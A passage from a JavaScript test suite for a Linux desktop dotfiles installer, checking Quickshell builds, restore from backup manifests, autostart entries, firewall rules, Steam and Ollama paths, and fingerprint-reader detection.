        const src = fs.readFileSync(path.join(root, "modules/20-sell.sh"), "utf8");
        assert.match(src, /qs_pin\(\) \{(?:(?!\n\}).)*?root_write[\s\S]*?: > "\$QS_PIN_MARK"[\s\S]*?\n\}/s, "qs_pin records the pin it adds");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell QS_BUILD: auto keeps the Quickshell installed; git builds quickshell-git from the AUR in place of quickshell; release swaps back — before the shell's installer; QS_PIN only for release (4.25)", () => {
    const git = { pacman: '[ "$1" = -Qq ] && [ "$2" = quickshell-git ] && { echo quickshell-git; exit 0; }; exit 1' };
    let out = runMod("sell", {});
    assert.doesNotMatch(out, /aur_build quickshell-git|-Rdd/, "auto, release installed: nothing");
    out = runMod("sell", {}, git);
    assert.doesNotMatch(out, /aur_build quickshell-git|-Rdd|pacman -S --noconfirm quickshell/, "auto, git installed: kept");
    out = runMod("sell", { QS_BUILD: "git" });
    assert.match(out, /\[dry-run\] aur_build quickshell-git \(thay quickshell\)[\s\S]*scripts\/install\.sh --yes/, "built first, then the shell's installer");
    out = runMod("sell", { QS_BUILD: "release" }, git);
    assert.match(out, /sudo pacman -Sw --noconfirm quickshell\n[\s\S]*sudo pacman -Rdd --noconfirm quickshell-git\n[\s\S]*sudo pacman -S --noconfirm quickshell\n[\s\S]*scripts\/install\.sh --yes/, "downloaded before the git one is removed");
    out = runMod("sell", { QS_BUILD: "git" }, git);
    assert.doesNotMatch(out, /aur_build quickshell-git/, "already git: nothing");
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-pin-"));
    try {
        const conf = path.join(d, "pacman.conf"); fs.writeFileSync(conf, "[options]\n");
        out = runMod("sell", { QS_PIN: "yes" }, git, { PACMAN_CONF: conf });
        assert.doesNotMatch(out, /Ghim Quickshell/, "quickshell-git is the AUR's: not pinned");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
    const src = fs.readFileSync(path.join(root, "modules/20-sell.sh"), "utf8");
    assert.match(src, /^# when: QS_PIN \| QS_BUILD!=git$/m);
    assert.match(fs.readFileSync(path.join(root, "lib/qshook.sh"), "utf8"), /'Target = quickshell-git'/, "the Qt check after a quickshell-git upgrade too");
});

test("quickshell-git and a Qt update: the root service never builds it (an AUR PKGBUILD doesn't run unattended); the check names rebuild-quickshell.sh, which rebuilds it from the AUR as the user (4.25)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsg-"));
    try {
        const bin = path.join(d, "bin"), log = path.join(d, "calls"); fs.mkdirSync(bin);
        const w = (n, b) => fs.writeFileSync(path.join(bin, n), "#!/bin/sh\n" + b + "\n", { mode: 0o755 });
        w("pacman", `case "$*" in "-Qq quickshell-git") echo quickshell-git; exit 0;; "-Q qt6-base") echo "qt6-base 6.13.0-1";; esac; exit 1`);
        w("systemctl", `echo "systemctl $*" >> "${log}"; exit 0`);
        const qs = path.join(d, "quickshell"); fs.writeFileSync(qs, "x\0006.12.1\0y");
        const env = { ...process.env, PATH: bin + ":" + process.env.PATH, LANG: "C" };
        let r = spawnSync("sh", [path.join(root, "scripts/quickshell-qt-check.sh"), "--hook", qs], { encoding: "utf8", env });
        assert.match(r.stdout, /built on Qt 6\.12\.1[\s\S]*rebuild-quickshell\.sh \(quickshell-git/);
        assert.ok(!fs.existsSync(log), "no background rebuild started");
        r = spawnSync("bash", [path.join(root, "scripts/rebuild-quickshell.sh"), "--auto"], { encoding: "utf8", env });
        assert.equal(r.status, 0);
        assert.match(r.stdout, /quickshell-git: not rebuilt by the service/);
        assert.match(fs.readFileSync(path.join(root, "scripts/rebuild-quickshell.sh"), "utf8"), /AUR_REBUILD=1 exec bash .*aur-build\.sh" quickshell-git/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("downloaded code never runs on the TTY's sudo ticket: fisher pinned + checked, Claude's installer detached (audit R2#1)", () => {
    const style = fs.readFileSync(path.join(root, "modules/35-style.sh"), "utf8");
    assert.doesNotMatch(style, /fisher\/main\//);
    assert.match(style, /sha256sum -c/);
    assert.match(style, /untrusted /);
    assert.match(fs.readFileSync(path.join(root, "modules/81-claude.sh"), "utf8"), /untrusted bash -c/);
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; untrusted sh -c 'tty >/dev/null 2>&1 && echo HAS_TTY || echo NO_TTY'`], { encoding: "utf8", env: { ...process.env, DOT_DRY: "0" } });
    assert.match(r.stdout, /NO_TTY/);
    assert.match(fs.readFileSync(path.join(root, "engine/run.sh"), "utf8"), /GIT_TERMINAL_PROMPT=0/);
});

test("restore: undoes a run from its manifest — moved files back, repo links removed, system files put back (audit R1#4)", asUser, () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-rest-"));
    try {
        const home = path.join(d, "home"), B = path.join(home, ".dotfiles-backup", "20260101-000000");
        fs.mkdirSync(path.join(B, ".config/kitty"), { recursive: true });
        fs.mkdirSync(path.join(home, ".config/kitty"), { recursive: true });
        fs.writeFileSync(path.join(B, ".config/kitty/kitty.conf"), "mine");
        fs.mkdirSync(path.join(B, "root/etc"), { recursive: true }); fs.writeFileSync(path.join(B, "root/etc/fstab"), "# saved\n", { mode: 0o644 });
        fs.symlinkSync(path.join(root, "home/.config/kitty/kitty.conf"), path.join(home, ".config/kitty/kitty.conf"));
        const k = path.join(home, ".config/kitty/kitty.conf");
        fs.writeFileSync(path.join(B, "manifest.tsv"), `home\t${k}\nlink\t${k}\nroot\t/etc/fstab\tsaved\nroot\t/etc/sddm.conf.d/20-hoangducdt-wayland.conf\tnew\n`);
        const r = spawnSync("bash", [path.join(root, "install.sh"), "--restore", "--dry-run"], { encoding: "utf8", env: { ...process.env, HOME: home, DOT_LANG: "vi" } });
        const out = r.stdout + r.stderr;
        assert.match(out, /\[dry-run\] \/etc\/fstab ← \S+\/root\/etc\/fstab/);
        assert.match(out, /sudo rm -f -- \/etc\/sddm\.conf\.d\/20-hoangducdt-wayland\.conf/);
        fs.writeFileSync(path.join(d, "sudo"), "#!/bin/sh\necho \"SUDO $*\"\n", { mode: 0o755 });
        const r3 = spawnSync("bash", [path.join(root, "install.sh"), "--restore", "20260101-000000"], { encoding: "utf8", env: { ...process.env, HOME: home, DOT_LANG: "vi", PATH: d + ":" + process.env.PATH, DOT_TEST_BIN: d } });
        assert.equal(fs.readFileSync(k, "utf8"), "mine", r3.stdout + r3.stderr);
        assert.ok(!fs.lstatSync(k).isSymbolicLink());
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("restore: a program autostart_add put in niri's autostart file is taken out again; one there before the run stays (5.8)", asUser, () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-auto-"));
    try {
        const home = path.join(d, "home"), B = path.join(home, ".dotfiles-backup", "20260101-000000"), f = path.join(home, ".config/niri/cfg/autostart.local.kdl");
        fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, 'spawn-at-startup "mine" // old\n');
        const add = id => spawnSync("bash", ["-c", '. "$DOT/lib/common.sh"; BACKUP="$T_B"; autostart_add "$1" "exec x"', "x", id], { encoding: "utf8", env: { ...process.env, DOT: root, HOME: home, DOT_DRY: "0", T_B: B } });
        add("kdeconnect"); add("kdeconnect"); add("old");
        const man = fs.readFileSync(path.join(B, "manifest.tsv"), "utf8");
        assert.equal(man, "autostart\tkdeconnect\n", "noted once; one there from before not noted");
        assert.match(fs.readFileSync(f, "utf8"), / \/\/ kdeconnect$/m);
        const r = spawnSync("bash", [path.join(root, "install.sh"), "--restore", "20260101-000000"], { encoding: "utf8", env: { ...process.env, HOME: home, DOT_LANG: "vi" } });
        const after = fs.readFileSync(f, "utf8");
        assert.doesNotMatch(after, /kdeconnect/, r.stdout + r.stderr);
        assert.match(after, / \/\/ old$/m, "the line that was there before the run stays");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("system files are saved before their first change and listed in the manifest", () => {
    const out = runMod("drives", { DRIVES: "DDDD=/mnt/Data" }, { lsblk: LSBLK });
    assert.match(out, /sao lưu \/etc\/fstab/);
    const src = ["10-base", "15-gpu", "40-login", "70-network", "80-ollama"].map(m => fs.readFileSync(path.join(root, "modules", m + ".sh"), "utf8")).join("\n");
    assert.doesNotMatch(src, /sudo tee/);
});

test("home: an include of config.kdl with no file gets an empty one (niri would refuse the whole config); dead repo links removed (audit R1#5)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-inc-"));
    try {
        const home = path.join(d, "home"), niri = path.join(home, ".config/niri");
        fs.mkdirSync(path.join(niri, "cfg"), { recursive: true });
        fs.writeFileSync(path.join(niri, "config.kdl"), 'include "./cfg/new.kdl"\ninclude "sell-x.kdl"\n');
        fs.symlinkSync(path.join(root, "home/.config/niri/cfg/gone.kdl"), path.join(niri, "cfg/gone.kdl"));
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; niri_fill_includes; drop_dead_links`], { encoding: "utf8", env: { ...process.env, HOME: home, DOT_DRY: "0" } });
        assert.ok(fs.existsSync(path.join(niri, "cfg/new.kdl")), r.stderr);
        assert.ok(fs.existsSync(path.join(niri, "sell-x.kdl")));
        assert.ok(!fs.existsSync(path.join(niri, "cfg/gone.kdl")) && !(() => { try { fs.lstatSync(path.join(niri, "cfg/gone.kdl")); return true; } catch { return false; } })());
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("autostart: apps that need a sign-in start only when their profile exists", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-auto-"));
    try {
        const bin = path.join(d, "bin"), home = path.join(d, "home"), ran = path.join(d, "ran");
        fs.mkdirSync(bin); fs.mkdirSync(home);
        for (const n of ["discord", "steam"]) fs.writeFileSync(path.join(bin, n), `#!/bin/sh\necho ${n} >> "${ran}"\n`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "busctl"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
        const lineOf = (mod, id) => {
            const m = runMod(mod, {}, { ufw: "exit 0" }).match(new RegExp(`autostart\\.local\\.kdl \\+= ${id}: spawn-sh-at-startup "([^"]*)" // ${id}`));
            assert.ok(m, mod + ": no autostart line for " + id);
            return m[1];
        };
        const lines = { discord: lineOf("apps", "discord"), steam: lineOf("gaming", "steam") };
        const login = () => {
            fs.rmSync(ran, { force: true });
            for (const l of Object.values(lines)) spawnSync("sh", ["-c", l], { env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home }, timeout: 10000 });
            return fs.existsSync(ran) ? fs.readFileSync(ran, "utf8").trim().split("\n").sort() : [];
        };
        assert.deepEqual(login(), [], "no profile yet: nothing pops up at the first login");
        fs.mkdirSync(path.join(home, ".config/discord/Local Storage"), { recursive: true });
        fs.mkdirSync(path.join(home, ".local/share/Steam/config"), { recursive: true });
        fs.writeFileSync(path.join(home, ".local/share/Steam/config/loginusers.vdf"), "x");
        assert.deepEqual(login(), ["discord", "steam"], "signed in before: started at login");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("autostart: personal apps are not in the shared config; a module adds its app once the tray is up (audit R1#16, R3#15, R3#19)", () => {
    const shared = fs.readFileSync(path.join(root, "home/.config/niri/cfg/autostart.kdl"), "utf8").split("\n").filter(l => !/^\s*\/\//.test(l)).join("\n");
    for (const app of ["discord", "steam", "ghost-downloader", "onedrivegui", "fcitx5"]) assert.doesNotMatch(shared, new RegExp(app), app);
    assert.match(fs.readFileSync(path.join(root, "home/.config/niri/config.kdl"), "utf8"), /include "\.\/cfg\/autostart\.local\.kdl"/);
    const out = runMod("apps", { PKGS_APPS: "discord" });
    assert.match(out, /autostart\.local\.kdl \+= discord: .*StatusNotifierWatcher.*exec discord --start-minimized/);
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-as-"));
    try {
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; autostart_add discord "exec discord --start-minimized"; autostart_add discord "exec discord"; cat "$HOME/.config/niri/cfg/autostart.local.kdl"`], { encoding: "utf8", env: { ...process.env, HOME: d, DOT_DRY: "0" } });
        assert.equal((r.stdout.match(/\/\/ discord$/gm) || []).length, 1, r.stdout + r.stderr);
        assert.match(r.stdout, /exec discord" \/\/ discord/);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("session: XDG_CURRENT_DESKTOP names GNOME after niri so Chromium/Electron use the keyring, also for systemd/D-Bus started apps (4.5.2)", () => {
    const strip = f => fs.readFileSync(path.join(root, f), "utf8").split("\n").filter(l => !/^\s*\/\//.test(l)).join("\n");
    assert.match(strip("home/.config/niri/cfg/misc.kdl"), /XDG_CURRENT_DESKTOP\s+"niri:GNOME"/);
    assert.match(strip("home/.config/niri/cfg/autostart.kdl"), /spawn-sh-at-startup\s+"dbus-update-activation-environment --systemd XDG_CURRENT_DESKTOP\b[^"]*"/);
});

test("services: the firewall is a choice (warned), SSH stays reachable; docker and Lotus say what they allow (audit R4#10, R2#6, R2#7)", () => {
    let out = runMod("services", { FIREWALL: "no" });
    assert.doesNotMatch(out, /ufw --force enable/);
    out = runMod("services", { FIREWALL: "yes" }, { systemctl: `case "$*" in *"is-enabled sshd"*) exit 0;; esac; echo "REAL CALL systemctl $*" >&2; exit 0` });
    assert.match(out, /ufw allow ssh/);
    for (const m of ["90-services", "60-dev", "45-input"]) assert.match(fs.readFileSync(path.join(root, "modules", m + ".sh"), "utf8"), /^# warn: /m, m);
});

test("services: ufw opens LocalSend (53317 tcp+udp) only from the private ranges", () => {
    let out = runMod("services", { FIREWALL: "yes" });
    for (const net of ["192.168.0.0/16", "10.0.0.0/8", "172.16.0.0/12"])
        for (const proto of ["tcp", "udp"])
            assert.match(out, new RegExp("ufw allow from " + escRe(net) + " to any port 53317 proto " + proto));
    assert.doesNotMatch(out, /ufw allow (?!from )[^\n]*53317/, "never open to everyone");
    out = runMod("services", { FIREWALL: "no" });
    assert.doesNotMatch(out, /53317/, "no firewall: nothing to open");
    for (const f of ["README.md", "README.En.md", "README.Zh.md"]) assert.match(fs.readFileSync(path.join(root, f), "utf8"), /53317/, f);
});

test("niri config: no numlock by default, no fixed output name, no blur behind games (audit R3#11, #18, R5#23)", () => {
    const cfg = n => fs.readFileSync(path.join(root, "home/.config/niri/cfg", n), "utf8").split("\n").filter(l => !/^\s*\/\//.test(l)).join("\n");
    assert.doesNotMatch(cfg("input.kdl"), /^\s*numlock/m);
    assert.doesNotMatch(cfg("rules.kdl"), /open-on-output "DP-1"/);
    assert.match(cfg("rules.kdl"), /gamescope[\s\S]*?border \{ off; \}[\s\S]*?blur false/);
});

test("home: files the shell / apps change are copied, not linked — the repo stays clean; later edits are kept (audit R1#2, R4#7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-copy-"));
    try {
        const home = path.join(d, "home");
        fs.mkdirSync(path.join(home, ".config/fish"), { recursive: true });
        fs.writeFileSync(path.join(home, ".config/fish/config.fish"), "# from before\n");
        fs.mkdirSync(path.join(home, ".config/kitty"), { recursive: true });
        fs.symlinkSync(path.join(root, "home/.config/kitty/kitty.conf"), path.join(home, ".config/kitty/kitty.conf"));
        const link = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; link_home`], { encoding: "utf8", env: { ...process.env, HOME: home, DOT_DRY: "0", BACKUP: path.join(d, "bk") } });
        let r = link();
        const kitty = path.join(home, ".config/kitty/kitty.conf"), fish = path.join(home, ".config/fish/config.fish");
        assert.ok(!fs.lstatSync(kitty).isSymbolicLink(), r.stderr);
        assert.equal(fs.readFileSync(kitty, "utf8"), fs.readFileSync(path.join(root, "home/.config/kitty/kitty.conf"), "utf8"));
        assert.ok(!fs.lstatSync(path.join(home, ".config/niri/cfg/rules.kdl")).isSymbolicLink());
        assert.equal(fs.readFileSync(fish, "utf8"), fs.readFileSync(path.join(root, "home/.config/fish/config.fish"), "utf8"));
        assert.equal(fs.readFileSync(path.join(d, "bk/.config/fish/config.fish"), "utf8"), "# from before\n");
        assert.ok(fs.lstatSync(path.join(home, ".config/fastfetch/config.jsonc")).isSymbolicLink());
        fs.appendFileSync(kitty, "font_size 14\n");
        r = link();
        assert.match(fs.readFileSync(kitty, "utf8"), /font_size 14/, r.stderr);
        for (const l of fs.readFileSync(path.join(root, "home.copy"), "utf8").split("\n").filter(x => x)) assert.ok(fs.existsSync(path.join(root, "home", l)), l);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("backup_root: the backup folders belong to the user (only the copy runs as root) (re-audit R1#1)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-br-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "sudo"), `#!/bin/sh\necho "SUDO $*" >> "${d}/sudo.log"\nexec "$@"\n`, { mode: 0o755 });
        const f = path.join(d, "etc.conf"); fs.writeFileSync(f, "x");
        const B = path.join(d, "bk");
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; backup_root "$T_F"; backup_root "$T_F"`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, BACKUP: B, DOT_DRY: "0", DOT_ROOT_LEDGER: path.join(d, "ledger"), T_F: f } });
        assert.doesNotMatch(fs.readFileSync(path.join(d, "sudo.log"), "utf8").replaceAll(path.join(d, "ledger"), "<ledger>"), /SUDO mkdir (?!-p -m 0700 -- <ledger>$)/m, r.stderr);
        assert.equal((fs.readFileSync(path.join(B, "manifest.tsv"), "utf8").match(/^root\t/gm) || []).length, 1);
        assert.equal(fs.readFileSync(path.join(B, "root" + f), "utf8"), "x");
        assert.doesNotMatch(fs.readFileSync(path.join(d, "sudo.log"), "utf8"), /SUDO (cp|chown|tar -x|install|mv)\b/);
        const sd = path.join(d, "theme"); fs.mkdirSync(sd); fs.writeFileSync(path.join(sd, "a.qml"), "y");
        spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; root_dir_note "$T_SD"`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, BACKUP: B, DOT_DRY: "0", T_SD: sd } });
        assert.equal(fs.readFileSync(path.join(B, "root" + sd, "a.qml"), "utf8"), "y");
        assert.doesNotMatch(fs.readFileSync(path.join(d, "sudo.log"), "utf8"), /SUDO (cp|chown)\b/);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("Steam libraries: trimmed, no duplicates, the installer's temporary places refused, the default added, each listed once", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-steam2-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "pgrep"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const a = path.join(d, "A", "Steam"), b = path.join(d, "B", "Steam"), c = path.join(d, "C", "Steam");
        const tmp = "/run/user/1000/hoangducdt-dot.Xy12/drives/u1/Games/Steam";
        const libs = `${a}; ${b} ;${a}/;${tmp}; relative/x`;
        const r = spawnSync("bash", [path.join(root, "scripts/steam-libraries.sh")], { encoding: "utf8", cwd: d, env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, STEAM_LIBS: libs, STEAM_DEFAULT_LIBRARY: c } });
        assert.equal(r.status, 0, r.stderr);
        const vdf = fs.readFileSync(path.join(d, ".local/share/Steam/config/libraryfolders.vdf"), "utf8");
        const paths = [...vdf.matchAll(/"path"\s+"([^"]*)"/g)].map(m => m[1]);
        assert.deepEqual(paths, [path.join(d, ".local/share/Steam"), a, b, c]);
        assert.equal((r.stdout.match(/\+ /g) || []).length, 3, r.stdout);
        assert.match(r.stdout + r.stderr, /hoangducdt-dot\.Xy12[^\n]*bỏ qua|bỏ qua[^\n]*hoangducdt-dot\.Xy12/);
        assert.ok(!fs.existsSync("/run/user/1000/hoangducdt-dot.Xy12"));
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("ollama: a models folder on the installer's temporary browse place is refused with a plain reason", () => {
    const out = runMod("ollama", { OLLAMA_MODELS: "/run/user/1000/hoangducdt-dot.60Aw4c/drives/58a4/Ollama Model" }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
    assert.doesNotMatch(out, /ollama override/);
    assert.match(out, /chỗ xem tạm của bộ cài/);
});

test("ollama (4.11): an Ollama models store from a previous install is used as is, not a new empty subfolder", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-oll-"));
    try {
        const store = path.join(d, "models");
        fs.mkdirSync(path.join(store, "blobs"), { recursive: true });
        fs.mkdirSync(path.join(store, "manifests/registry.ollama.ai/library/qwen3"), { recursive: true });
        fs.writeFileSync(path.join(store, "blobs/sha256-" + "a".repeat(64)), "x");
        fs.writeFileSync(path.join(store, "manifests/registry.ollama.ai/library/qwen3/8b"), "{}");
        let out = runMod("ollama", { OLLAMA_MODELS: store }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
        assert.match(out, new RegExp("ollama override: OLLAMA_MODELS=" + store + "$", "m"));
        assert.match(out, new RegExp("chown -R ollama:ollama " + store + "$", "m"));
        assert.doesNotMatch(out, /ollama-models/);
        fs.writeFileSync(path.join(store, "notes.txt"), "mine");
        out = runMod("ollama", { OLLAMA_MODELS: store }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
        assert.match(out, new RegExp("chown -R ollama:ollama " + store + "/ollama-models$", "m"));
        fs.rmSync(path.join(store, "notes.txt"));
        fs.writeFileSync(path.join(store, "blobs/photo.jpg"), "x");
        out = runMod("ollama", { OLLAMA_MODELS: store }, { lspci: "echo VGA: Intel", findmnt: "echo /" });
        assert.match(out, new RegExp("chown -R ollama:ollama " + store + "/ollama-models$", "m"));
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("network: with avahi, systemd-resolved stops announcing mDNS (resolve only) and LLMNR", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    const sets = { IFACE: "enp5s0", LAN_NAME: "enp5s0", DNS_OVER_TLS: "no" };
    let out = runMod("network", sets, { ip, pacman: '[ "$1" = -Q ] && [ "$2" = avahi ] && exit 0; exit 1' });
    assert.match(out, /ghi \/etc\/systemd\/resolved\.conf\.d\/zz-hoangducdt-mdns\.conf/);
    assert.match(out, /MulticastDNS=resolve/);
    assert.match(out, /LLMNR=no/);
    out = runMod("network", sets, { ip });
    assert.doesNotMatch(out, /resolved\.conf\.d\/zz-hoangducdt-mdns/);
});

test("package lists: one package name per line, every file ends with a newline (an appended name never glues onto the last one)", () => {
    for (const f of fs.readdirSync(path.join(root, "packages")).filter(f => f.endsWith(".txt"))) {
        const s = fs.readFileSync(path.join(root, "packages", f), "utf8");
        assert.ok(s.endsWith("\n"), f + " has no final newline");
        for (const l of s.replace(/#.*/g, "").split("\n").map(l => l.trim()).filter(Boolean))
            assert.match(l, /^[a-z0-9@._+-]+$/, f + ": " + l);
    }
});

test("login: zz-… comes last; the effective DisplayServer is the last one SDDM reads (R3#8)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sddm-"));
    try {
        const w = (n, t) => { fs.writeFileSync(path.join(d, n), t); return path.join(d, n); };
        const a = w("a.conf", "[General]\nDisplayServer=x11\n"), b = w("b.conf", "[Theme]\nDisplayServer=x11\n[General]\nDisplayServer = wayland\n");
        const c = w("c.conf", "[Users]\nMaximumUid=6000\n"), e = w("e.conf", "[General]\nDisplayServer=x11\n");
        const ds = (...f) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/40-login.sh"; sddm_display_server "$@"`, "x", ...f], { encoding: "utf8" });
        assert.equal(ds(a, b, c).stdout.trim(), "wayland");
        assert.equal(ds(a, b, c, e).stdout.trim(), "x11 " + e);
        assert.equal(ds(c).stdout.trim(), "");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("services: pkgfile's database is kept fresh (pkgfile-update.timer), not only filled once", () => {
    const out = runMod("services", {}, { pkgfile: "exit 0" });
    assert.match(out, /sudo systemctl enable pkgfile-update\.timer/);
});

test("services: plocate's database is filled now and kept fresh (plocate-updatedb.timer)", () => {
    const out = runMod("services", {}, { plocate: "exit 0" });
    assert.match(out, /sudo updatedb/);
    assert.match(out, /sudo systemctl enable plocate-updatedb\.timer/);
});

test("services: on btrfs, updatedb indexes subvolumes (PRUNE_BIND_MOUNTS = no), backed up first (audit 7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-udb-"));
    try {
        const conf = path.join(d, "updatedb.conf");
        fs.writeFileSync(conf, 'PRUNE_BIND_MOUNTS = "yes"\nPRUNEPATHS = "/tmp"\n');
        const on = runMod("services", {}, { plocate: "exit 0", findmnt: "echo btrfs" }, { DOT_UPDATEDB_CONF: conf });
        assert.match(on, new RegExp("\\[dry-run\\] .*" + escRe(conf)), on);
        const off = runMod("services", {}, { plocate: "exit 0", findmnt: "echo ext4" }, { DOT_UPDATEDB_CONF: conf });
        assert.doesNotMatch(off, new RegExp(escRe(conf)));
        fs.writeFileSync(conf, 'PRUNE_BIND_MOUNTS = "no"\n');
        assert.doesNotMatch(runMod("services", {}, { plocate: "exit 0", findmnt: "echo btrfs" }, { DOT_UPDATEDB_CONF: conf }), new RegExp("ghi.*" + escRe(conf)), "already no: nothing written");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("fingerprint: fprintd only with a fingerprint reader (by name or by a readers-only vendor)", () => {
    const usb = l => ({ lsusb: "cat <<'U'\nBus 001 Device 002: ID 046d:c52b Logitech, Inc. Unifying Receiver\n" + l + "\nU" });
    const NOSYS = { DOT_SYS: "/nonexistent", DOT_HWDB: "/nonexistent" };
    assert.match(runMod("fingerprint", {}, usb("Bus 003 Device 004: ID 27c6:609c Shenzhen Goodix Technology Co.,Ltd."), NOSYS), /pkg_install fprintd python-gobject/);
    assert.match(runMod("fingerprint", {}, usb("Bus 003 Device 004: ID 06cb:00bd Synaptics, Inc. Prometheus MIS Touch Fingerprint Reader"), NOSYS), /pkg_install fprintd/);
    assert.doesNotMatch(runMod("fingerprint", {}, usb("Bus 003 Device 004: ID 06cb:0078 Synaptics, Inc. Touchpad"), NOSYS), /pkg_install fprintd/);
    assert.doesNotMatch(runMod("fingerprint", {}, usb(""), NOSYS), /pkg_install fprintd/);
});

test("fingerprint: a reader libfprint supports is found by its USB id, unnamed or not; detect() turns the module on (audit 7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-fp-"));
    try {
        const hwdb = path.join(d, "fp.hwdb"), sys = path.join(d, "sys");
        fs.writeFileSync(hwdb, "# Supported by libfprint driver synaptics\nusb:v06CBp00F9*\n ID_AUTOSUSPEND=1\n\n# Supported by libfprint driver elan\nusb:v04F3p0C7E*\n\n# Known unsupported devices\nusb:v06CBp0081*\n");
        const dev = (name, v, p) => { const x = path.join(sys, "bus/usb/devices", name); fs.mkdirSync(x, { recursive: true }); fs.writeFileSync(path.join(x, "idVendor"), v + "\n"); fs.writeFileSync(path.join(x, "idProduct"), p + "\n"); };
        const plain = { lsusb: "echo 'Bus 003 Device 004: ID 06cb:00f9 Synaptics, Inc.'" };
        const env = { DOT_SYS: sys, DOT_HWDB: hwdb };
        const det = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/94-fingerprint.sh"; detect && echo on || echo off`], { encoding: "utf8", env: { ...process.env, ...env } }).stdout.trim();
        dev("usb1", "1d6b", "0002");
        assert.doesNotMatch(runMod("fingerprint", {}, plain, env), /pkg_install fprintd/, "no reader in sysfs, unnamed in lsusb");
        assert.equal(det(), "off");
        dev("1-3", "06cb", "00f9");
        assert.match(runMod("fingerprint", {}, plain, env), /pkg_install fprintd python-gobject/, "Synaptics 06cb:00f9 by id");
        assert.equal(det(), "on");
        fs.rmSync(path.join(sys, "bus/usb/devices/1-3"), { recursive: true });
        dev("1-4", "04f3", "0c7e");
        assert.match(runMod("fingerprint", {}, { lsusb: "echo 'Bus 003 Device 004: ID 04f3:0c7e Elan Microelectronics Corp.'" }, env), /pkg_install fprintd/, "ELAN 04f3:0c7e by id");
        fs.rmSync(path.join(sys, "bus/usb/devices/1-4"), { recursive: true });
        dev("1-5", "06cb", "0081");
        assert.doesNotMatch(runMod("fingerprint", {}, { lsusb: "echo 'Bus 003 Device 004: ID 06cb:0081 Synaptics, Inc.'" }, env), /pkg_install fprintd/, "known unsupported");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
    assert.match(fs.readFileSync(path.join(root, "modules/94-fingerprint.sh"), "utf8"), /^# default: auto$/m);
});

test("gaming: Steam's LAN ports (Remote Play, local transfers) are open to private networks only", () => {
    const out = runMod("gaming", { PKGS_GAMING: "" }, { ufw: "exit 0" });
    for (const net of ["192.168.0.0/16", "10.0.0.0/8", "172.16.0.0/12"]) assert.match(out, new RegExp(`sudo ufw allow from ${escRe(net)} to any app Steam`));
    assert.doesNotMatch(out, /ufw allow (to any )?app Steam|ufw allow 270/);
});

test("gaming: without NVIDIA (GPU=none / not recognised) mesa lib32-mesa come before the gaming meta (audit 5 R3#3)", () => {
    for (const [sets, fakes, vk] of [[{ GPU: "none" }, {}, "swrast"], [{ GPU: "auto" }, { lspci: "echo 'VGA compatible controller: Red Hat, Inc. Virtio 1.0 GPU'" }, "swrast"],
        [{ GPU: "amd" }, {}, "radeon"], [{ GPU: "intel" }, {}, "intel"]]) {
        const out = runMod("gaming", sets, { ufw: "exit 0", ...fakes });
        assert.match(out, new RegExp(`pkg_install mesa lib32-mesa vulkan-${vk} lib32-vulkan-${vk} cachyos-gaming-meta `), JSON.stringify(sets) + "\n" + out);
    }
    for (const [sets, fakes] of [[{ GPU: "nvidia" }, {}], [{ GPU: "auto" }, { lspci: "echo 'VGA compatible controller: NVIDIA Corporation AD104'" }]]) {
        const out = runMod("gaming", sets, { ufw: "exit 0", ...fakes });
